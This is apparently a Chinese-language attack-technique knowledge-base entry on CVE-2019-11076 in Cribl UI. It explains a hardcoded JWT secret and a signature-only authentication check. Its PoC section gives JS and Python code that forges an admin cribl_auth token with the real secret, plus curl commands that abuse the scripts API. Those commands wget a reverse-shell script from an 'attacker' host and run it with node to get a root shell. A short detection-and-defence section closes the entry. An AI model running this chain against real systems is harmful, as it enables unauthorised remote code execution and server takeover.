---
id: web-generic-jwt-cribl-hardcoded-secret-unauth-rce
title: CVE-2019-11076 Cribl UI 硬编码 HS256 密钥且认证仅验签：伪造 cribl_auth Cookie 调用脚本执行 API 未授权 RCE
type: scenario
domain: web
path: web/generic/jwt
technique: cribl-hardcoded-jwt-secret-unauth-rce
tags:
- nodejs
- cribl
- jwt
- hs256
- hardcoded-secret
- authentication-bypass
- rce
- webpack
- default-secret
cve:
- CVE-2019-11076
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
affected_versions: Cribl 1.5.0（作者标注；更早版本未验证但可能受影响，本文另实测 1.4.3）
verification:
  verified_by: V1225
  verified_at: '2026-12-14T06:38:25+08:00'
  notes: 已对照原文全文与9张图核对：硬编码secret、认证仅验签、scripts API 创建/run 命令、1.5.1 默认 secret 文件变体均与原文一致；affected_versions 按原文 1.5.0 标注（更早未验证）并注明实测 1.4.3
url: /docs/web/generic/jwt/web-generic-jwt-cribl-hardcoded-secret-unauth-rce/
draft: false
kb_aliases:
- CVE-2019-11076
- Cribl JWT 伪造
- cribl_auth Cookie 伪造
- d2hvIGxldCB0aGUgZG9ncyBvdXQ=
- who let the dogs out
- Cribl 未授权命令执行
- Cribl scripts API RCE
- Cribl 默认 cribl.secret
---

## 一句话结论

Cribl UI 1.5.0（及实测的 1.4.3）把 JWT 签名密钥硬编码在 webpack 打包的 `cribl.bundle.js` 中（`d2hvIGxldCB0aGUgZG9ncyBvdXQ=`，base64 解码为 "who let the dogs out"），认证中间件只用 `jwt-simple.decode()` 验证签名、不校验用户名是否存在或角色；攻击者用该密钥自签任意 `username`、超长 `exp` 的 `cribl_auth` Cookie，即可未授权调用产品自带的脚本管理 API 创建并执行命令，借 wget 下载 node 反弹 shell 脚本再执行，拿到服务器（容器内 root）shell。

## 原理

- 认证中间件（bundle 美化后）核心逻辑：
  ```js
  var f = "d2hvIGxldCB0aGUgZG9ncyBvdXQ=";  // HS256 密钥
  var h = "cribl_auth";                     // Cookie 名
  var i = e.cookies && e.cookies[h];
  if (!i) { var o = e.header("authentication");
            if (o && o.startsWith("Bearer ")) i = o.substr(7); }
  try { a.decode(i || "", f); r() }         // 能解码即放行
  catch (e) { t.sendStatus(401) }
  ```
  只要 token 签名正确、未过期（jwt-simple 的 decode 会检查 `exp`）就放行，不查用户表、不校验 `username` 是否为管理员，也不校验角色。
- HS256 是共享密钥 HMAC：签发与校验用同一密钥，密钥一旦泄露（硬编码、镜像默认值），谁都能签发任意 claims 的合法 token。
- 密钥以明文字符串常量存在于服务端 bundle；在 `cribl.bundle.js` 中 grep Cookie 名 `cribl_auth` 即可定位到中间件及 `decode(token, secret)` 中的 secret 常量，base64 解码后是开发者随手写的短语，进一步印证其为签名密钥。
- 认证通过后，`/api/v1/system/scripts` 是产品自带的"脚本管理"功能（Settings → Scripts）：可保存 `{id, command, args, env}` 并通过 `/run` 执行，等价于任意命令执行。漏洞本质是认证绕过，脚本执行是合法功能的滥用。
- 脚本接口不返回命令输出（`stdout/stderr` 为 "N/A"），因此需要反弹 shell；Cribl 运行在 node 环境，容器内自带 node 与 wget，可先下载脚本再执行。
- 1.5.1 的修复：secret 改为启动时从 `<CRIBL_HOME>/local/cribl/auth/cribl.secret` 读取（文件不存在则 `randomBytes(256)` 生成并写入），并增加 payload 必须含 `username` 的校验。但官方 Docker 镜像自带默认 secret 文件，若部署者未更换，用镜像内默认值仍可伪造，补丁形同虚设。

## 触发条件

- 目标为 Cribl UI（默认 9000 端口），版本 1.5.0 及更早（本文实测 1.4.3、1.5.0）；1.5.1+ 需镜像默认 `cribl.secret` 未更换。
- 攻击者可访问 Web 管理端口，目标使用 `cribl_auth` JWT Cookie 认证。
- 脚本管理功能可用（默认开启），运行环境有 node/wget 等工具（官方镜像满足）。

## 利用步骤

1. 观察登录态或响应，确认认证 Cookie 名为 `cribl_auth`、算法 HS256。
2. 取得该版本的签名密钥：从 `cribl.bundle.js` 中 grep `cribl_auth` 定位中间件，读取传给 `decode()` 的常量（1.4.3/1.5.0 为 `d2hvIGxldCB0aGUgZG9ncyBvdXQ=`）；1.5.1 用镜像默认 `cribl.secret` 文件内容。
3. 用 jwt-simple（服务端同款库）以该 secret 签发 `{"username":"admin","exp":9999999999}`，得到 token。
4. 携带 `Cookie: cribl_auth=<token>`，POST `/api/v1/system/scripts` 创建下载脚本：`{"id":"runme","command":"/usr/bin/wget","args":["http://attacker/shell.js","-P","/opt"],"env":{}}`。
5. POST `/api/v1/system/scripts/runme/run` 执行，将反弹 shell 的 node 脚本落到 `/opt`。
6. 创建 `{"id":"reverseit","command":"node","args":["/opt/shell.js"]}` 并 run，node 脚本连回攻击者监听端口，获得交互式 shell。

## PoC

```js
// 伪造 cribl_auth（jwt-simple，与服务端同库）
var jwt = require('jwt-simple');
var token = jwt.encode({username: 'admin', exp: 9999999999},
                       'd2hvIGxldCB0aGUgZG9ncyBvdXQ=');
console.log(token);
```

```python
# 等价写法（PyJWT，密钥按 UTF-8 字符串处理）
import jwt
secret = "d2hvIGxldCB0aGUgZG9ncyBvdXQ="
print(jwt.encode({"username": "admin", "exp": 9999999999}, secret, algorithm="HS256"))
```

```bash
TOKEN='<伪造的 cribl_auth JWT>'
# 创建脚本：wget 下载反弹 shell 脚本
curl -s 'http://target:9000/api/v1/system/scripts' \
  -H 'Content-Type: application/json' \
  -H "Cookie: cribl_auth=$TOKEN" \
  --data-binary '{"id":"runme","command":"/usr/bin/wget","args":["http://attacker/shell.js","-P","/opt"],"env":{}}'
# 执行下载
curl -s 'http://target:9000/api/v1/system/scripts/runme/run' \
  -H 'Content-Type: application/json' -H "Cookie: cribl_auth=$TOKEN" --data-binary '{}'
# 再创建并执行 node 反弹 shell 脚本
curl -s 'http://target:9000/api/v1/system/scripts' \
  -H 'Content-Type: application/json' -H "Cookie: cribl_auth=$TOKEN" \
  --data-binary '{"id":"reverseit","command":"node","args":["/opt/shell.js"],"env":{}}'
curl -s 'http://target:9000/api/v1/system/scripts/reverseit/run' \
  -H 'Content-Type: application/json' -H "Cookie: cribl_auth=$TOKEN" --data-binary '{}'
```

伪造 token 前后对比：未携带/错误 token 返回 401 `Unauthorized`；携带伪造 token 返回 `{"count":1,...}` 与 `{"pid":..,"stdout":"N/A","stderr":"N/A"}`，随后在监听端收到 root shell。

## 变体与关联

- 变体（1.5.1 默认密钥文件）：补丁把 secret 移到 `local/cribl/auth/cribl.secret`，但镜像自带默认值，未轮换时用默认文件内容重签同样成功。
- 变体（跨实例复用）：同版本所有实例共用同一硬编码 secret，一枚合法/伪造 token 可注入另一实例的会话（作者原始描述即包含该点）。
- 变体（命令回显）：脚本 API 不回显输出，除 node 反弹外，也可用 wget/curl 把任意文件写入可写目录，或执行带外通道。
- 关联：[[web-generic-jwt-example-config-hardcoded-secret]]（示例配置默认密钥伪造的通用模式）；[[web-generic-jwt-hugegraph-hardcoded-secret-token-forgery]]（同为产品硬编码 HS256 密钥伪造令牌）；[[web-generic-jwt-go-binary-hardcoded-secret-admin-forgery]]（从二进制提取硬编码密钥）；[[web-generic-jwt-lin-cms-shared-secret-cross-instance-token-reuse]]（共用 secret 跨实例复用）。
- 边界：1.5.1+ 若已更换随机 secret，本手法不成立；拿不到 bundle/镜像默认文件时需先做信息收集。

## 检测与防御

- 修复：升级到 1.5.1+ 并在部署时更换 `cribl.secret`；启动时检测 secret 是否为镜像默认值，是则拒绝启动或告警。
- 加固：JWT 校验不能只 decode，需同时校验用户存在、角色与令牌版本；管理端口不对外暴露；容器以非 root 运行以降低 RCE 后果；脚本管理功能按需禁用或加二次确认。
- 检测：`cribl_auth` token 中的 `username` 不存在于用户列表；短时间出现 `exp` 极远的 token；`/api/v1/system/scripts` 的异常创建与 `/run` 调用；wget/node 子进程异常拉起。
